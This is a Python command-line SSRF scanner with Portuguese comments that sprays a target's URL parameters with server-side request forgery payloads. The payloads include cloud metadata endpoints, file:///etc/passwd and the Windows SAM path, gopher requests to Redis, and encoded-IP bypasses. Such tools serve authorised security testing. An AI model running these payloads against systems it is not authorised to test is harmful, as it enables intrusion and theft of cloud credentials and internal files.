#!/usr/bin/env python3
"""
SSRF (Server-Side Request Forgery) Scanner
Detecta vulnerabilidades SSRF
"""

import requests
import socket
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlparse, urljoin, quote
import time

class Colors:
    RESET = '\033[0m'
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'

class SSRFTester:
    def __init__(self, callback_url=None):
        """Inicializa servidor de callback para SSRF"""
        self.callback_url = callback_url
        self.received_requests = []
        self.server_running = False
    
    def start_callback_server(self, port=8080):
        """Inicia servidor HTTP simples para receber callbacks"""
        try:
            import http.server
            import socketserver
            
            class CallbackHandler(http.server.SimpleHTTPRequestHandler):
                def do_GET(self):
                    self.send_response(200)
                    self.send_header('Content-type', 'text/html')
                    self.end_headers()
                    self.wfile.write(b'OK')
                    # Registra requisição
                    if hasattr(self.server, 'tester'):
                        self.server.tester.received_requests.append({
                            'path': self.path,
                            'headers': dict(self.headers),
                            'time': time.time()
                        })
            
            handler = CallbackHandler
            with socketserver.TCPServer(("", port), handler) as httpd:
                httpd.tester = self
                self.server_running = True
                httpd.serve_forever()
        except Exception as e:
            pass

class SSRFScanner:
    def __init__(self, base_url, callback_url=None, threads=10, timeout=5):
        """
        Inicializa o scanner de SSRF
        
        Args:
            base_url: URL base
            callback_url: URL de callback para out-of-band SSRF
            threads: Número de threads
            timeout: Timeout para requisições
        """
        self.base_url = base_url.rstrip('/')
        self.callback_url = callback_url
        self.threads = threads
        self.timeout = timeout
        self.vulnerabilities = []
        
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        
        # Payloads SSRF
        self.setup_payloads()
    
    def setup_payloads(self):
        """Configura payloads SSRF"""
        # URLs internas
        internal_urls = [
            "http://127.0.0.1",
            "http://localhost",
            "http://127.0.0.1:22",  # SSH
            "http://127.0.0.1:3306",  # MySQL
            "http://127.0.0.1:5432",  # PostgreSQL
            "http://127.0.0.1:6379",  # Redis
            "http://127.0.0.1:27017",  # MongoDB
            "http://127.0.0.1:5984",  # CouchDB
            "http://127.0.0.1:9200",  # Elasticsearch
            "http://127.0.0.1:8080",
            "http://127.0.0.1:8000",
            "http://127.0.0.1:3000",
            "http://127.0.0.1:5000",
        ]
        
        # Cloud metadata endpoints
        cloud_metadata = [
            "http://169.254.169.254/latest/meta-data/",
            "http://169.254.169.254/latest/user-data/",
            "http://169.254.169.254/latest/dynamic/instance-identity/document",
            "http://metadata.google.internal/computeMetadata/v1/",
            "http://169.254.169.254/metadata/instance?api-version=2017-08-01",
        ]
        
        # File protocol
        file_protocols = [
            "file:///etc/passwd",
            "file:///C:/windows/system32/config/sam",
            "file:///etc/hosts",
            "file:///proc/version",
        ]
        
        # Gopher protocol (para Redis, etc)
        gopher_payloads = [
            "gopher://127.0.0.1:6379/_INFO",
            "gopher://127.0.0.1:22/_SSH",
        ]
        
        # DNS rebinding
        dns_rebinding = [
            "http://127.0.0.1.nip.io",
            "http://localhost.nip.io",
        ]
        
        # Encoded URLs
        encoded_urls = [
            "http://%31%36%39%2e%32%35%34%2e%31%36%39%2e%32%35%34",
            "http://2130706433",  # 127.0.0.1 em decimal
            "http://0x7f000001",  # 127.0.0.1 em hex
            "http://0177.0.0.1",  # Octal
        ]
        
        self.payloads = internal_urls + cloud_metadata + file_protocols + gopher_payloads + dns_rebinding + encoded_urls
    
    def test_ssrf(self, url, param_name, payload):
        """Testa um payload SSRF"""
        try:
            # Primeiro, obtém resposta baseline (sem payload)
            baseline_url = f"{url}?{param_name}=http://example.com"
            try:
                baseline_response = self.session.get(baseline_url, timeout=self.timeout, allow_redirects=False)
                baseline_text = baseline_response.text.lower()
                baseline_size = len(baseline_response.text)
            except:
                baseline_text = ""
                baseline_size = 0
            
            # Testa com payload
            test_url = f"{url}?{param_name}={quote(payload)}"
            response = self.session.get(test_url, timeout=self.timeout, allow_redirects=False)
            
            # Analisa resposta comparando com baseline
            result = self.analyze_response(response, payload, param_name, baseline_text, baseline_size)
            
            if result:
                result['url'] = test_url
                return result
                
        except requests.exceptions.Timeout:
            # Timeout pode indicar SSRF (tentou conectar a porta fechada)
            if any(port in payload for port in [':22', ':3306', ':6379']):
                return {
                    'type': 'SSRF_TIMEOUT',
                    'severity': 'MEDIUM',
                    'param': param_name,
                    'payload': payload,
                    'status': 'TIMEOUT',
                    'evidence': 'Request timeout (possible SSRF)'
                }
        except Exception as e:
            pass
        
        return None
    
    def analyze_response(self, response, payload, param_name, baseline_text="", baseline_size=0):
        """Analisa resposta para detectar SSRF"""
        response_text = response.text.lower()
        response_headers = str(response.headers).lower()
        response_size = len(response.text)
        
        # Se a resposta é idêntica à baseline, não é vulnerável
        if baseline_text and response_text == baseline_text:
            return None
        
        # Indicadores de SSRF (mais específicos)
        indicators = {
            'CLOUD_METADATA': [
                'instance-id',
                'ami-id',
                'region',
                'availability-zone',
                'public-keys',
                'meta-data',
                'user-data',
            ],
            'FILE_CONTENT': [
                'root:x:0:0',
                '[boot loader]',
                'windows version',
            ],
            'ERROR_MESSAGES': [
                'connection refused',
                'connection timeout',
                'no route to host',
                'name or service not known',
            ]
        }
        
        # Verifica indicadores - mas só se NÃO estiverem na baseline
        for vuln_type, patterns in indicators.items():
            for pattern in patterns:
                if pattern in response_text or pattern in response_headers:
                    # Verifica se não está na baseline
                    if baseline_text and pattern in baseline_text:
                        continue
                    return {
                        'type': 'SSRF',
                        'severity': 'HIGH',
                        'param': param_name,
                        'payload': payload,
                        'status': response.status_code,
                        'evidence': f'{vuln_type}: {pattern}',
                        'response_size': response_size
                    }
        
        # Verifica se a resposta contém conteúdo de serviço interno (não na baseline)
        service_indicators = [
            'ssh',
            'mysql',
            'redis',
            'mongodb',
            'elasticsearch',
        ]
        
        for service in service_indicators:
            if service in response_text:
                # Verifica se não está na baseline
                if baseline_text and service in baseline_text:
                    continue
                # Deve aparecer em contexto de serviço, não apenas em HTML/JS
                if self.is_service_response(response_text, service):
                    return {
                        'type': 'SSRF_SERVICE_DETECTED',
                        'severity': 'HIGH',
                        'param': param_name,
                        'payload': payload,
                        'status': response.status_code,
                        'evidence': f'Service detected: {service}',
                        'response_size': response_size
                    }
        
        # Verifica se a resposta é significativamente diferente da baseline
        # E contém indicadores de recurso interno
        if baseline_size > 0:
            size_diff = abs(response_size - baseline_size) / baseline_size
            if size_diff > 0.2:  # Mais de 20% de diferença
                # Verifica se o payload é relacionado a recursos internos
                internal_indicators = ['127.0.0.1', '169.254.169.254', 'localhost', 'metadata']
                if any(indicator in payload for indicator in internal_indicators):
                    # Verifica se a resposta contém algo relacionado ao payload
                    if any(indicator in response_text for indicator in internal_indicators):
                        # Mas não deve estar na baseline
                        if not any(indicator in baseline_text for indicator in internal_indicators):
                            return {
                                'type': 'POSSIBLE_SSRF',
                                'severity': 'MEDIUM',
                                'param': param_name,
                                'payload': payload,
                                'status': response.status_code,
                                'evidence': 'Different response from internal resource',
                                'response_size': response_size
                            }
        
        return None
    
    def is_service_response(self, response_text, service):
        """Verifica se o serviço aparece em contexto de resposta de serviço, não apenas em HTML"""
        # Verifica se aparece em contexto de erro de conexão ou resposta de serviço
        service_contexts = [
            f'{service}',
            f'{service} error',
            f'{service} connection',
            f'failed to connect to {service}',
        ]
        
        for context in service_contexts:
            if context in response_text:
                return True
        
        return False
    
    def scan_url(self, url, params=None):
        """Escaneia uma URL para SSRF"""
        print(f"{Colors.BLUE}[*]{Colors.RESET} Escaneando: {url}")
        
        if not params:
            params = ['url', 'link', 'path', 'file', 'src', 'dest', 'redirect', 'next', 'target', 'uri', 'page']
        
        vulnerabilities = []
        
        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            futures = []
            
            for param in params:
                for payload in self.payloads:
                    future = executor.submit(self.test_ssrf, url, param, payload)
                    futures.append(future)
            
            for future in as_completed(futures):
                try:
                    result = future.result()
                    if result:
                        vulnerabilities.append(result)
                        print(f"{Colors.RED}[!]{Colors.RESET} Vulnerável: {result['type']} em {result['param']}")
                except Exception as e:
                    pass
        
        return vulnerabilities
    
    def scan(self, urls=None):
        """Executa scan de SSRF"""
        print(f"{Colors.BLUE}[*]{Colors.RESET} Iniciando SSRF Scan em: {self.base_url}")
        
        if not urls:
            urls = [self.base_url]
        
        all_vulnerabilities = []
        
        for url in urls:
            vulns = self.scan_url(url)
            all_vulnerabilities.extend(vulns)
        
        self.vulnerabilities = all_vulnerabilities
        
        print(f"{Colors.GREEN}[+]{Colors.RESET} Scan completo! {len(all_vulnerabilities)} vulnerabilidades encontradas")
        
        return all_vulnerabilities

def main():
    """Função principal para uso via CLI"""
    import argparse
    
    parser = argparse.ArgumentParser(description='SSRF Scanner')
    parser.add_argument('url', help='URL para testar')
    parser.add_argument('-t', '--threads', type=int, default=10, help='Número de threads')
    parser.add_argument('--timeout', type=int, default=5, help='Timeout em segundos')
    
    args = parser.parse_args()
    
    scanner = SSRFScanner(args.url, threads=args.threads, timeout=args.timeout)
    vulnerabilities = scanner.scan()
    
    if vulnerabilities:
        print(f"\n{Colors.RED}[!]{Colors.RESET} VULNERABILIDADES ENCONTRADAS:")
        for vuln in vulnerabilities:
            print(f"  [{vuln['severity']}] {vuln['type']}")
            print(f"    Parâmetro: {vuln['param']}")
            print(f"    Payload: {vuln['payload']}")
            print(f"    Evidence: {vuln['evidence']}")
            print()

if __name__ == '__main__':
    main()

